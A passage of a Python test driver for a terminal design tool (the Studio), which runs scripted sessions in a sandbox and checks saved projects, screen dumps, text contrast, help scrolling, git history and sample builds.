#!/usr/bin/env python3
"""Drive the Studio with a scripted session and check what it left behind.

    run.py --studio BIN --source DIR --test NAME [--work DIR] [--keep]

A test is DIR/NAME.script (the kit's --script steps). Its first lines may
say `# size CxR` and `# args ...`. The Studio runs in a fresh directory
with HOME and XDG_DATA_HOME inside it, so nothing reaches the real home.
Then the check named NAME below reads the saved project, the frame dumps
and anything else the session wrote, and fails with a reason.
"""
import argparse
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
STUDIO, ENV, PREFIX = None, None, None
SANITIZED = False       # the Studio under test is built with the sanitizers (--sanitized)


class Failure(Exception):
    pass


def patient(seconds):
    """A time limit chosen for a free machine, stretched by how overcommitted this one is now: load over
    processors, at least 1 and at most 10 (the same rule as tools/gallery/chrome.mjs). On a runner with 142
    ready to run on 32 processors, the Studio's check of every choice ran past its 600 seconds with nothing
    wrong in it. Limits only, never a measurement. Where the load cannot be read, the limit is as written."""
    try:
        return seconds * min(max(os.getloadavg()[0] / (os.cpu_count() or 1), 1), 10)
    except (AttributeError, OSError):
        return seconds


def expect(condition, message):
    if not condition:
        raise Failure(message)


# ---- reading what the session left -----------------------------------------

def cells(path):
    """A dump as {(x, y): (scalar, fg, bg)}."""
    out = {}
    with open(path) as f:
        for line in f:
            p = line.split()
            if len(p) >= 5:
                out[(int(p[0]), int(p[1]))] = (int(p[2]), int(p[3]), int(p[4]))
    return out


def size(grid):
    return (max(x for x, _ in grid) + 1, max(y for _, y in grid) + 1)


def text(grid, y, x0=0, x1=None):
    w, _ = size(grid)
    x1 = w if x1 is None else x1
    # The sky behind the Studio is drawn in upper half blocks: read them as blanks.
    return ''.join(' ' if c == 0x2580 else chr(c) for c in (grid.get((x, y), (32,))[0] for x in range(x0, x1)))


def screen(grid):
    _, h = size(grid)
    return '\n'.join(text(grid, y) for y in range(h))


def contrast(a, b):
    """The contrast of two 0xrrggbb colours as WCAG 2 counts it, 1 to 21."""
    def light(c):
        v = [((c >> shift) & 255) / 255 for shift in (16, 8, 0)]
        r, g, b_ = (x / 12.92 if x <= 0.04045 else ((x + 0.055) / 1.055) ** 2.4 for x in v)
        return 0.2126 * r + 0.7152 * g + 0.0722 * b_ + 0.05
    la, lb = light(a), light(b)
    return max(la, lb) / min(la, lb)


def hard_to_read(grid, least=4.5):
    """The letters and digits that stand at less than this to 1 on what is behind them: [(x, y, letter, contrast)]."""
    return [(x, y, chr(c), round(contrast(fg, bg), 2)) for (x, y), (c, fg, bg) in sorted(grid.items(), key=lambda i: (i[0][1], i[0][0]))
            if chr(c).isalnum() and contrast(fg, bg) < least]


def canvas_origin(grid):
    """Where design cell (0, 0) is drawn: inside the corner of the canvas frame, right of the bar."""
    w, h = size(grid)
    for y in range(2, min(h, 20)):
        for x in range(30, w - 1):
            if grid.get((x, y), (0,))[0] == 0x256d and grid.get((x + 1, y), (0,))[0] in (0x252c, 0x2500):
                return x + 1, y + 1
    raise Failure('no canvas in the frame')


def unspaced(s):
    """Letter-spaced capitals read as words: 'S H E L F' -> 'SHELF'."""
    return s.replace(' ', '')


def library(work):
    return os.path.join(work, 'data', 'nocturne', 'studio', 'screens')


def project(work, name='untitled.nocturne.json'):
    """A saved screen: in the library (where Ctrl+S saves), or beside the session."""
    path = os.path.join(library(work), name)
    if not os.path.exists(path):
        path = os.path.join(work, name)
    expect(os.path.exists(path), f'{name} was not saved')
    with open(path) as f:
        return json.load(f)


def element(doc, ident):
    for e in doc['elements']:
        if e['id'] == ident:
            return e
    raise Failure(f'no element {ident} in the saved project')


# ---- the checks ------------------------------------------------------------

def check_select_cover(work, out):
    doc = project(work)
    label, panel = element(doc, 'label1'), element(doc, 'panel1')
    # The panel was placed over the label; a second click reached the label and the drag moved it.
    expect((panel['x'], panel['y']) == (33, 10), f'the panel moved: {panel["x"]},{panel["y"]}')
    expect((label['x'], label['y']) != (39, 14), 'the covered label was not moved')
    expect(label['x'] < 39 and label['y'] < 14, f'the label moved the wrong way: {label["x"]},{label["y"]}')
    # Then Shift+arrows resized it.
    expect((label['width'], label['height']) == (21, 2), f'shift+arrows did not resize: {label["width"]}x{label["height"]}')
    # Handles: the panel's bottom-right handle pulled out by 6 by 2.
    expect((panel['width'], panel['height']) == (36, 10), f'the handle drag gave {panel["width"]}x{panel["height"]}, not 36x10')


def check_keyed_select(work, out):
    grid = cells(os.path.join(work, 'keyed.cells'))
    desk = screen(grid)
    # The configurator in the bar names the selection under its tabs.
    expect('label1' in text(grid, 6, 0, 56), 'a click where the keyed label is drawn did not select it:\n' + text(grid, 6, 0, 56))
    doc = project(work)
    keys = element(doc, 'label1').get('motion', {}).get('x', {}).get('track', {}).get('keys', [])
    at = {k.get('atUs', 0): k['value'] for k in keys}
    expect(at.get(0) == 39, f'the first key is not x 39 at 0 s: {keys}')
    # Left by 10 from 70; the drag may snap a cell onto a guide.
    expect(at.get(1000000) is not None and 58 <= at[1000000] <= 62, f'dragging the keyed label did not key x near 60 at 1 s: {keys}')
    del desk


def check_big_screen(work, out):
    doc = project(work)
    expect(doc['viewport'] == {'columns': 400, 'rows': 120}, f'viewport is {doc["viewport"]}')
    label = element(doc, 'label1')
    # Placed at the centre of what was showing after panning, far from the top-left corner.
    expect(label['x'] > 100 and label['y'] > 30, f'the label was not placed at the panned centre: {label["x"]},{label["y"]}')
    grid = cells(os.path.join(work, 'big1.cells'))
    s = screen(grid)
    expect('showing columns' in s and 'of 400' in s and 'of 120' in s, 'no indication of the visible part')
    expect('A quiet line' in s, 'the placed label is not drawn in the view')


def check_layout(work, out):
    for name in ('80x24', '120x36', '166x50', '240x70'):
        grid = cells(os.path.join(work, f'layout-{name}.cells'))
        w, h = size(grid)
        expect(f'{w}x{h}' == name, f'dump is {w}x{h}, not {name}')
        s = screen(grid)
        flat = unspaced(s)
        for word in ('NOCTURNE', 'SHELF'):
            expect(word in flat, f'{name}: {word} is missing')
        # The placed label is selected: the bar configures it, with what each option does.
        for word in ('A quiet line', 'pause', 'save', 'label1', 'The column of the piece'):
            expect(word in s, f'{name}: "{word}" is missing')
        # With nothing open over the screen, every word on it can be read.
        faint = hard_to_read(grid)
        expect(not faint, f'{name}: {len(faint)} letters stand at less than 4.5 to 1 on what is behind them: {faint[:12]}')


def starters(source):
    with open(os.path.join(source, '..', 'starters.json')) as f:
        return json.load(f)


def shelf_first(items, query):
    """The starter the shelf's filter puts first, as the Studio matches it."""
    q = query.lower()
    for i, st in enumerate(items):
        if any(q in (st.get(k) or '').lower() for k in ('label', 'op', 'group', 'hint')):
            return i
    return -1


def every_kind_plan(source):
    """For each starter: how to find it on the shelf, its id, and where it should end up."""
    items = starters(source)
    plan, counts = [], {}
    for i, st in enumerate(items):
        phrase = next(q for q in (st['label'], st['hint'].rstrip('.'), st['hint']) if shelf_first(items, q) == i)
        # Stop typing once Enter will select this starter. Each keystroke draws the whole scene.
        query = next(phrase[:n] for n in range(1, len(phrase) + 1) if shelf_first(items, phrase[:n]) == i)
        stem = st['op'].replace('-', '')
        counts[stem] = counts.get(stem, 0) + 1
        w, h = min(st['width'], 96), min(st['height'], 28)
        x0, y0 = max(0, min(48 - w // 2, 96 - w)), max(0, min(14 - h // 2, 28 - h))
        plan.append({'query': query, 'id': f'{stem}{counts[stem]}', 'x': min(x0 + 6, 95), 'y': min(y0 + 3, 27), 'w': w + 1, 'h': h + 1,
                     'label': st['label']})
    return plan


def script_every_kind(source):
    lines = ['# size 170x50', '# Every material: found with the shelf filter, placed at the centre,',
             '# dragged right 6 and down 3, then made a cell wider and taller.', 'wait 200']
    for step in every_kind_plan(source):
        lines += ['key /', f'text {step["query"]}', 'key enter', 'drag 113 22 119 25 66',
                  'key right shift', 'key down shift']
    lines.append('key s ctrl')
    return '\n'.join(lines) + '\n'


def check_every_kind(work, out):
    doc = project(work)
    plan = every_kind_plan(os.path.join(HERE))
    expect(len(doc['elements']) == len(plan), f'{len(doc["elements"])} pieces were placed, not {len(plan)}')
    wrong = []
    for step in plan:
        e = element(doc, step['id'])
        if abs(e['x'] - step['x']) > 1 or abs(e['y'] - step['y']) > 1 or (e['width'], e['height']) != (step['w'], step['h']):
            wrong.append(f'{step["label"]} ({step["id"]}): at {e["x"]},{e["y"]} {e["width"]}x{e["height"]}, '
                         f'wanted {step["x"]},{step["y"]} {step["w"]}x{step["h"]}')
    expect(not wrong, 'pieces that did not move or resize:\n  ' + '\n  '.join(wrong))


def check_editors(work, out):
    doc = project(work)
    e = element(doc, 'choice1')['fields']
    labels = [x.get('label') for x in e.get('entries', [])]
    expect(labels == ['Copper', 'Tidal', 'Pearl', 'Pearl'], f'entries after add, remove and move up: {labels}')
    expect(e.get('kind') == 'select', f'kind is {e.get("kind")}, not select')
    expect(e.get('selected') == 2, f'selected is {e.get("selected")}, not 2')
    expect(e.get('enabled') is False, f'enabled is {e.get("enabled")}, not off')
    sheet = screen(cells(os.path.join(work, 'editors-sheet.cells')))
    expect('Interaction' in sheet and 'hitTestable' in sheet, 'the options sheet does not show the Interaction layer')


def check_timeline(work, out):
    new = screen(cells(os.path.join(work, 'timeline-new.cells')))
    expect(' 60 s ' in new, 'a new screen does not show a 60 s timeline')
    natural = screen(cells(os.path.join(work, 'timeline-natural.cells')))
    expect(' 12 s ' in natural, 'two waves of 4 s and 6 s did not give a 12 s timeline')
    chosen = screen(cells(os.path.join(work, 'timeline-chosen.cells')))
    expect(' 30 s ' in chosen and 'loop 12 s' in chosen, 'a typed length of 30 s, with the 12 s loop offered, is not shown')
    short = screen(cells(os.path.join(work, 'timeline-short.cells')))
    expect(' 8 s ' in short and '+1\u203a' in short, 'the key past a shortened end is not shown as out of range')
    doc = project(work)
    expect(abs(doc['seconds'] - 8) < 1e-6 and doc['secondsChosen'] is True, f'seconds {doc["seconds"]}, chosen {doc.get("secondsChosen")}')
    p2 = element(doc, 'progress2')
    keys = p2.get('motion', {}).get('x', {}).get('track', {}).get('keys', [])
    expect(any(abs(k.get('atUs', 0) - 20000000) <= 600000 for k in keys), f'the key at 20 s was not kept: {keys}')
    wave = p2['fields']['value']['expression']['round']['wave']
    expect(wave['periodUs'] == 6000000, f'the second wave period is {wave}')
    # The exported document loops what the Studio keyed, at the screen's length.
    run = subprocess.run([STUDIO, os.path.join(library(work), 'untitled.nocturne.json'), '--export', 'out'], cwd=work, capture_output=True, text=True, env=ENV)
    expect(run.returncode == 0, run.stdout + run.stderr)
    with open(os.path.join(work, 'out', 'scene.json')) as f:
        scene = json.load(f)
    slots = [c for c in scene['steps'] if c.get('id') == 'progress2__at']
    left = slots[0]['padding']['left']['expression']['round']['track']
    expect(left.get('repeat') == 'loop' and left['keys'][-1]['atUs'] == 8000000 and all(k['atUs'] <= 8000000 for k in left['keys']),
           f'the exported x track does not loop at 8 s: {left}')


SAMPLES = ['operations', 'form', 'logs', 'playing', 'viewer', 'agent']


def check_samples(work, out):
    """Each sample exports a C program that builds against the installed SDK and runs."""
    expect(PREFIX, 'run.py needs --prefix (the installed SDK) for the samples test')
    for name in SAMPLES:
        target = os.path.join(work, name)
        run = subprocess.run([STUDIO, '--sample', name, '--export', target], cwd=work, capture_output=True, text=True, env=ENV)
        expect(run.returncode == 0, f'{name}: export failed: {run.stdout}{run.stderr}')
        build = os.path.join(target, 'build')
        for step in (['cmake', '-S', os.path.join(target, 'c'), '-B', build, f'-DCMAKE_PREFIX_PATH={PREFIX}'],
                     ['cmake', '--build', build]):
            run = subprocess.run(step, capture_output=True, text=True)
            expect(run.returncode == 0, f'{name}: {" ".join(step[:2])} failed:\n{run.stdout[-3000:]}{run.stderr[-3000:]}')
            expect('warning' not in run.stdout + run.stderr or step[1] == '-S', f'{name}: the build warns:\n{run.stdout[-2000:]}{run.stderr[-2000:]}')
        exe = [os.path.join(build, f) for f in os.listdir(build) if os.access(os.path.join(build, f), os.X_OK) and os.path.isfile(os.path.join(build, f))]
        expect(len(exe) == 1, f'{name}: no single program in {build}: {exe}')
        run = subprocess.run(exe, capture_output=True, text=True, env=dict(ENV, NOCTURNE_APP_CHECK='4'), timeout=patient(300))
        expect(run.returncode == 0 and 'no command or frame refused' in run.stdout, f'{name}: the program failed:\n{run.stdout}{run.stderr}')
        print(f'  {name}: {run.stdout.strip()}')


def check_interaction(work, out):
    frames = [screen(cells(os.path.join(work, f'interaction-{k}.cells'))) for k in range(4)]
    expect('Accept the terms to send.' in frames[0] and 'CONFIRM' not in frames[0], 'the form did not start unvalidated')
    expect('Ready to send.' in frames[1] and '[x] I accept' in frames[1], 'checking the terms did not change the hint')
    expect('CONFIRM' in frames[2], 'Send did not show the confirmation')
    expect('CONFIRM' not in frames[3] and 'Sent' in frames[3], 'OK did not hide the confirmation and show the notification')


def git(work, *args):
    run = subprocess.run(['git', '-C', library(work)] + list(args), capture_output=True, text=True)
    expect(run.returncode == 0, f'git {" ".join(args)}: {run.stderr}')
    return run.stdout


def check_library(work, out):
    expect('May this screen be shown in the public Gallery?' in screen(cells(os.path.join(work, 'library-question.cells'))),
           'the first save did not ask about the Gallery')
    expect(os.path.isdir(os.path.join(library(work), '.git')), 'the library is not a Git repository')
    log = git(work, 'log', '--format=%s')
    messages = log.strip().split('\n')
    print('  git log of the library:\n' + '\n'.join('    ' + m for m in messages))
    expect(messages[0] == 'Prepare Untitled for the Gallery' and messages[1].startswith('Restore') and
           messages[2:] == ['Save Untitled', 'Save Untitled', 'Allow the Gallery to show Untitled', 'Save Untitled'],
           f'the history is not three saves, the answer, a restore and a share: {messages}')
    doc = project(work)
    ops = [e['op'] for e in doc['elements']]
    expect(ops == ['label'], f'the restored screen is not the first version: {ops}')
    expect(doc.get('gallery', {}).get('share') == 'yes', f'the Gallery answer was not kept: {doc.get("gallery")}')
    shared = os.path.join(library(work), 'shared', 'untitled')
    for name in ('scene.json', 'project.json', 'preview.cells', 'README.md'):
        expect(os.path.exists(os.path.join(shared, name)), f'the submission has no {name}')
    expect(not git(work, 'status', '--porcelain').strip(), 'the library has uncommitted changes')
    expect(not git(work, 'remote').strip(), 'the Studio added a remote')


def check_demo(work, out):
    doc = project(work)
    expect(doc['seconds'] == 4, f'the demonstration did not make the timeline 4 s: {doc["seconds"]}')
    title, bar = element(doc, 'label1'), element(doc, 'progress1')
    expect(bar['y'] > title['y'], 'the bar was not moved under the title')
    keys = bar['fields']['value']['expression']['round']['track']['keys']
    expect([k['value'] for k in keys] == [62, 96] and keys[0].get('atUs', 0) == 0 and abs(keys[1]['atUs'] - 3000000) < 200000,
           f'the bar is not keyed 62 at 0 s and 96 at 3 s: {keys}')
    expect('C O D E' in screen(cells(os.path.join(work, 'demo-code.cells'))) or 'CODE' in unspaced(screen(cells(os.path.join(work, 'demo-code.cells')))),
           'the code sheet did not open')


def check_logs(work, out):
    frames = [cells(os.path.join(work, f'logs-{k}.cells')) for k in range(3)]
    first, second = screen(frames[0]), screen(frames[1])
    expect('access.log \u00b7 2.4 MB' in first, 'the detail pane does not start on access.log')
    expect('error.log \u00b7 180 KB' in second, 'selecting error.log did not change the detail pane')
    # The tail: design rows 15..25, columns 33..95.
    ox, oy = canvas_origin(frames[2])
    lines = [text(frames[2], oy + y, ox + 33, ox + 96).strip(' >') for y in range(15, 26)]
    lines = [l.strip() for l in lines if l.strip()]
    expect(lines and all('ERROR' in l for l in lines), f'the filtered tail holds other lines: {lines}')
    print('  filtered tail:\n' + '\n'.join('    ' + l for l in lines))


def check_inkin(work, out):
    grids = [cells(os.path.join(work, f'inkin-{k}.cells')) for k in 'abd']
    rows = []
    for grid in grids:
        ox, oy = canvas_origin(grid)
        # The sky's stars share the row: read the title alone.
        row = ''.join(' ' if (0x2800 <= ord(c) <= 0x28ff or c in '\u00b7.+*\u22c6\u2726\u2727') else c for c in text(grid, oy + 5, ox + 3, ox + 37))
        rows.append(' '.join(row.split()))
    expect(rows[0] == 'Velvet Circuitry' and rows[2] == 'Lantern Protocol', f'the track did not change: {rows}')
    expect(rows[1] not in ('Velvet Circuitry', 'Lantern Protocol'), f'the new track appeared without its entrance: {rows}')


def label_inks(path):
    """The foreground of the first cell of each "A quiet line" on the stage, top to bottom."""
    grid = cells(path)
    inks = []
    x0 = canvas_origin(grid)[0]
    for y in range(size(grid)[1]):
        row = text(grid, y, x0)
        if 'A quiet line' in row:
            inks.append(grid[(x0 + row.index('A quiet line'), y)][1])
    return inks


def check_resources(work, out):
    doc = project(work)
    commands = {c['id']: c for c in doc['commands']}
    paint, material = commands.get('paint1'), commands.get('material1')
    expect(paint and paint['op'] == 'paint' and paint['kind'] == 'solid' and paint['solid']['space'] == 'oklch',
           f'no solid OKLCH paint made from nothing: {doc["commands"]}')
    expect(material and material['op'] == 'material' and material.get('ink') == 'paint1', f'the material is not inked with paint1: {material}')
    expect(element(doc, 'label1')['fields'].get('material') == 'material1', 'the material was not assigned to label1')
    ink = element(doc, 'label2')['fields']['foreground']
    expect(isinstance(ink, dict) and ink.get('space') == 'oklch' and ink.get('gamut') == 'clip', f'the keyed colour is not an OKLCH colour: {ink}')
    tracks = [c['expression']['track']['keys'] for c in ink['channels']]
    times = [k['atUs'] for k in tracks[0]]
    expect(len(times) == 2 and times[0] == 0 and 1500000 < times[1] < 3000000 and all([k['atUs'] for k in t] == times for t in tracks),
           f'the colour is not keyed at 0 s and near 2 s on every channel: {tracks}')
    expect([t[1]['value'] for t in tracks] == [0.8, 0.15, 30], f'the second key is not the typed oklch 0.8 0.15 30: {tracks}')
    # The frames: label1 in the paint's blue; label2 at its first colour, then at the typed one.
    # 0x59aaf8 and 0xff9783 are nt_color_to_rgba of oklch 0.72 0.14 250 and oklch 0.8 0.15 30.
    start, later = label_inks(os.path.join(work, 'resources-start.cells')), label_inks(os.path.join(work, 'resources-later.cells'))
    print(f'  inks at 0 s {[hex(i) for i in start]}, at {times[1] / 1e6:.2f} s {[hex(i) for i in later]}')
    # The frame is drawn a microsecond either side of the key: a step either way in a channel.
    def near(got, want):
        return len(got) == len(want) and all(all(abs((g >> s & 255) - (w >> s & 255)) <= 2 for s in (0, 8, 16)) for g, w in zip(got, want))
    expect(near(start, [0x59aaf8, 0xb7b8d2]) and near(later, [0x59aaf8, 0xff9783]), 'the frames do not show the material and the keyed colour')


def stock_materials(source):
    """The stock material names, from the scene vocabulary's own list."""
    text_ = open(os.path.join(source, '..', '..', '..', 'src', 'scene_assets.c')).read()
    start = text_.index('#define STOCK_MATERIALS')
    names = ' '.join(re.findall(r'"([^"]*)"', text_[start:text_.index('#define', start + 10)])).split()
    expect(len(names) >= 20 and 'oklch-hue' in names and 'pattern-plasma' in names, f'the stock material list was not read: {names}')
    return names


def check_materials(work, out):
    """Where a piece takes a material, the list names every stock material with what it is; picking one the screen
    already holds names that one, picking another makes it under its own name, and each of the screen's own
    materials is described in the list."""
    names = stock_materials(os.path.dirname(os.path.abspath(__file__)))
    listed = screen(cells(os.path.join(work, 'materials-list.cells')))
    missing = [n for n in names if not re.search(r'(?<![\w-])' + re.escape(n) + r'(?![\w-])', listed)]
    expect(not missing, f'the material list does not name these stock materials: {missing}\n{listed}')
    expect('material1' in listed and '+ new material' in listed, 'the list lost the screen\'s own material or the new one:\n' + listed)
    reused = screen(cells(os.path.join(work, 'materials-reused.cells')))
    expect("names material1, the screen's own oklch-hue material" in reused, 'picking oklch-hue did not say it names material1:\n' + reused)
    filtered = screen(cells(os.path.join(work, 'materials-filter.cells')))
    expect('pattern-plasma' in filtered and 'pattern-wave' not in filtered, 'typing did not narrow the list to pattern-plasma:\n' + filtered)
    own = screen(cells(os.path.join(work, 'materials-own.cells')))
    expect('The stock material pattern-plasma.' in own, 'the list does not say what the screen\'s own pattern-plasma is:\n' + own)
    doc = project(work)
    materials = {c['id']: c for c in doc['commands'] if c['op'] == 'material'}
    expect(sorted(materials) == ['material1', 'pattern-plasma'], f'the screen does not hold exactly the two materials: {doc["commands"]}')
    expect(materials['material1'].get('stock') == 'oklch-hue' and materials['pattern-plasma'] == {'op': 'material', 'id': 'pattern-plasma', 'stock': 'pattern-plasma'},
           f'the materials are not the two stocks: {materials}')
    expect(element(doc, 'label1')['fields'].get('material') == 'pattern-plasma', f'label1 does not name pattern-plasma: {element(doc, "label1")}')
    print(f'  {len(names)} stock materials listed; oklch-hue named the one held; pattern-plasma made and described')


def check_fields(work, out):
    expect(' 0 problems' in out, out[-3000:])


def check_readable(work, out):
    """Every op's every field laid out at 100x30, 150x44 and 220x60, in the bar and the sheet: nothing cut off."""
    expect(' 0 clipped' in out, out[-3000:])
    print('  ' + out.strip().split('\n')[-1])


def check_choices(work, out):
    """Every choice and callback value the forms offer, for every starter and resource, set through the form: none refused."""
    expect(' 0 refused' in out, out[-4000:])
    # A camera flight's "+ add" makes a step the scene takes (a step needs a duration).
    refused_steps = [line for line in out.split('\n') if line.startswith('ADD') and 'flight.steps' in line]
    expect(not refused_steps, 'a flight step could not be added:\n' + '\n'.join(refused_steps[:5]))
    print('  ' + out.strip().split('\n')[-1])


def check_published(work, out):
    """A screen saved by the published Studio (fixtures/published-every-kind: its 47 starters placed by its own every_kind
    run) opens, and the scene takes and draws it."""
    expect('opened' in out and '47 pieces' in out, out)
    print('  ' + out.strip())


def check_packs(work, out):
    """Every component of every pack placed through the Studio in two palettes, drawing in its box, drawing what the
    scene's place op draws in the same screen cell for cell, reading back from the saved project, and applied to a
    backdrop, a layer view and a model view where it says it applies."""
    expect(' 0 failed' in out, out[-4000:])
    print('  ' + out.strip().split('\n')[-1])


def check_pack_sheet(work, out):
    opened = screen(cells(os.path.join(work, 'pack-0.cells')))
    expect('PACKS' in unspaced(opened) and 'ready components' in opened and 'Smooth gauge' in opened, 'the packs sheet did not open on its list')
    expect('CPU %' in screen(cells(os.path.join(work, 'pack-1.cells'))), 'the metric tile was not placed on the stage')
    doc = project(work)
    pieces = {e['id']: e for e in doc['elements']}
    tile = next((e for e in doc['elements'] if any(p.get('id', '').endswith('-value') for p in e.get('parts', []))), None)
    expect(tile is not None and tile['op'] == 'panel', f'no metric tile with its parts in the saved screen: {list(pieces)}')
    button = next((e for e in doc['elements'] if any(p.get('id', '').endswith('-state') for p in e.get('parts', []))), None)
    expect(button is not None, 'the arm button was not placed with its parts')
    rules = (button.get('data') or {}).get('rules', [])
    expect(len(rules) == 2 and rules[0]['do'] == 'set' and rules[0]['when'] == 'activated' and rules[0]['source'].endswith('-button'),
           f'the arm button did not bring its rules: {rules}')
    sky = next((e for e in doc['elements'] if e['op'] == 'backdrop'), None)
    expect(sky is not None, 'no backdrop on the screen')
    flight = sky['fields'].get('view', {}).get('camera', {}).get('flight', {})
    expect(flight.get('kind') == 'orbit' and sky['fields']['view'].get('background'), f'the orbit flight was not merged into the backdrop: {sky["fields"].get("view")}')
    path = os.path.join(library(work), 'packs', 'my-components.json')
    expect(os.path.exists(path), 'saving the selection did not write the pack of your own')
    with open(path) as f:
        mine = json.load(f)
    component = mine['components'][0]
    expect(mine['format'] == 'nocturne.pack.v1' and component['commands'][0]['id'] == '$id' and
           component['commands'][0]['view']['background'].startswith('$'), f'the saved component is not tokenized: {component["commands"][0]}')
    listed = screen(cells(os.path.join(work, 'pack-2.cells')))
    expect('(yours)' in listed and 'from Untitled' in listed, 'the saved component is not listed as yours')


def check_help(work, out):
    """The help says every key, whole: its descriptions are wrapped inside its box and nothing of the desk shows
    through it. At 80x24 it does not fit: the arrows, Page Down, End and Home move through it, its last row says
    how much is below, and the keys of the buttons a narrow bar hides are reached. Another key closes it. At 200x60
    it shows everything at once and says so; at 120x30 its title is its own."""
    def shot(name):
        return cells(os.path.join(work, f'help-{name}.cells'))

    def box(name):
        """The help's rows between its frame's sides, top to bottom; and the frame's width."""
        grid = shot(name)
        rows = []
        for y in range(size(grid)[1]):
            line = text(grid, y)
            found = re.search(r'[│┃]([^│┃]*)[│┃]', line)
            if found and rows is not None:
                rows.append(found.group(1))
        return rows

    def last(name):
        rows = [r for r in box(name) if r.strip()]
        return rows[-1].strip() if rows else ''

    last_lines = ('leave; asks first when changes are not saved',)
    hidden = ('the sample screens: open one to see how it is made', 'ready components: preview, place, apply a flight',
              'the library: saved screens, their history, share', 'the menu: every function of the top bar')
    top = screen(shot('top'))
    expect('H O W   T H E   S T U D I O   W O R K S' in top, 'the help did not open')
    inside = '\n'.join(box('top'))
    # Nothing of the desk shows through: the shelf's words and the stage's ruler are not inside the box.
    for word in ('S H E L F', 'L A Y E R S', 'type to filter', 'pause'):
        expect(word not in inside, f'the desk shows through the help: "{word}" is inside its box')
    expect('place it at the centre of the stage, selected' in inside, 'the first entry is not whole')
    # Wrapped, not cut: an entry longer than the line goes on under itself.
    flat = re.sub(r'\s+', ' ', inside)
    expect('filter the shelf; enter places the first match' in flat, f'a long entry is cut at the box instead of wrapped')
    found = re.match(r'(\d+) more below: arrows, page down, wheel · other keys close', last('top'))
    expect(found, f'the help does not say how much is below it: {last("top")!r}')
    below = int(found.group(1))
    expect(below >= 10, f'at 80x24 the help says only {below} lines are below')
    expect(not any(line in flat for line in hidden + last_lines), 'at 80x24 the help shows its end without being moved')
    # Down moves one line; Page Down moves on; the count follows.
    found = re.match(r'(\d+) more below', last('down'))
    expect(found and int(found.group(1)) == below - 1, f'Down did not move the help by one line: {last("down")!r}')
    expect('place it at the centre of the stage' not in '\n'.join(box('down')), 'Down left the first entry in place')
    found = re.match(r'(\d+) more below', last('page'))
    expect(found and int(found.group(1)) == below - 7, f'Page Down did not move the help by six lines more: {last("page")!r}')
    # End shows the last entries: the keys of what a narrow bar hides, and how to leave.
    end = re.sub(r'\s+', ' ', '\n'.join(box('end')))
    for line in hidden + last_lines:
        expect(line in end, f'the end of the help does not show "{line}"')
    expect(last('end') == 'the end: arrows, page up, wheel · other keys close', f'the end of the help does not say it is the end: {last("end")!r}')
    expect('\n'.join(box('home')) == inside, 'Home did not go back to the top of the help')
    # Another key closes it, and does nothing else.
    closed = screen(shot('closed'))
    expect('H O W   T H E   S T U D I O' not in closed and 'label1' in closed, 'a key that does not move the help did not close it, or did more')
    # Tall enough: everything at once, and Down closes it as any key does.
    whole = re.sub(r'\s+', ' ', '\n'.join(box('whole')))
    expect('place it at the centre of the stage, selected' in whole and all(line in whole for line in hidden + last_lines),
           'at 200x60 the help does not show all of itself')
    expect(last('whole') == 'any key or a click closes this', f'the whole help does not say how to close it: {last("whole")!r}')
    expect('H O W   T H E   S T U D I O' not in screen(shot('whole-closed')), 'a key did not close the whole help')
    # At 120x30 the box reaches the top bar's row: its title is its own, not mixed with the bar's words.
    expect('H O W   T H E   S T U D I O   W O R K S' in screen(shot('120')), 'at 120x30 the title of the help is mixed with what is under it')
    # No key is cut: at 60x20 the keys' column holds the longest of them, and at 44x20 each key has a row of its own.
    narrow = '\n'.join(box('narrow'))
    expect('right-drag  ctrl+drag' in narrow and '…' not in narrow, 'at 60x20 a key of the help is cut')
    tight = box('tight')
    expect(any(r.strip() == 'right-drag  ctrl+drag' for r in tight) and '…' not in '\n'.join(tight),
           'at 44x20 a key of the help does not have a row of its own, whole')
    expect(any(r.strip() == 'HOW THE STUDIO WORKS' for r in tight), 'at 44x20 the title of the help does not fit its box')
    # In a window narrower than the sentence, the last row says the part that matters, whole.
    expect(re.match(r'\d+ more below: arrows move$', last('narrow')), f'at 60x20 the last row of the help is cut: {last("narrow")!r}')
    print(f'  help: {below} lines below at 80x24, reached by Down, Page Down and End; whole at 200x60; nothing shows through')


def check_desk_keys(work, out):
    """Backspace and Delete on a row of the desk never remove the piece. On its width and height they clear the value
    to type another: Escape and Enter on nothing keep the old one, a number sets it. A width beyond the largest
    screen is held at the largest screen's and the status line says so."""
    def shot(name):
        return cells(os.path.join(work, f'desk-{name}.cells'))

    def status(name):
        grid = shot(name)
        return text(grid, size(grid)[1] - 1)

    def row(name, label):
        """The value shown on the desk's row of that name."""
        for line in screen(shot(name)).split('\n'):
            found = re.match(rf'\s*{label}\s+(\S+)', line[:44])
            if found:
                return found.group(1)
        return None

    def there(name):
        expect('label1' in text(shot(name), 4), f'{name}: the piece is gone from the desk: {text(shot(name), 4).strip()}')

    there('focused')
    expect(row('focused', 'width') == '18', f'the label was not placed 18 wide: {row("focused", "width")}')
    # Backspace on the width: the piece stays, the value is cleared to be typed.
    there('cleared')
    expect(row('cleared', 'width') not in ('18', None) and 'width: type the new value and press Enter' in status('cleared'),
           f'Backspace on the width did not clear it to be typed: shown {row("cleared", "width")}, said {status("cleared").strip()}')
    there('kept')
    expect(row('kept', 'width') == '18', f'Escape did not keep the width: {row("kept", "width")}')
    there('set')
    expect(row('set', 'width') == '12', f'a width typed after Backspace was not set: {row("set", "width")}')
    # Delete on the height, then Enter on nothing: kept, and said.
    there('empty')
    expect(row('empty', 'height') == '1' and 'height is as it was: nothing was typed.' in status('empty'),
           f'Enter on an empty height did not keep it: shown {row("empty", "height")}, said {status("empty").strip()}')
    # Refused: a width of ten million is held at the largest screen's, and the Studio goes on.
    there('limited')
    expect(row('limited', 'width') == '4000' and 'width is 4000, as far as a piece goes: the largest screen is 4000 by 2000 cells.' in status('limited'),
           f'a width of 10000000 was not held at 4000 and said: shown {row("limited", "width")}, said {status("limited").strip()}')
    # Delete on each of the twelve rows under the height: whatever each row does with it, the piece stays.
    there('walked')
    saved = project(work)['elements']
    expect([(e['id'], e['width'], e['height']) for e in saved] == [('label1', 4000, 1)], f'the saved screen is not the one label, 4000 by 1: {saved}')
    print('  Backspace and Delete cleared, kept and set a size without removing the piece; 10000000 was held at 4000')


def prepare_unsaved(work):
    """The program the session imports, beside it."""
    shutil.copy(os.path.join(fixtures(HERE), 'hello.py'), os.path.join(work, 'hello.py'))


def check_unsaved(work, out):
    """Work that is not saved is asked about before it is put away: a sample, an import typed or dropped, a library
    screen opened, shared or restored, and leaving the Studio (from the sheet of all options too) each ask once the
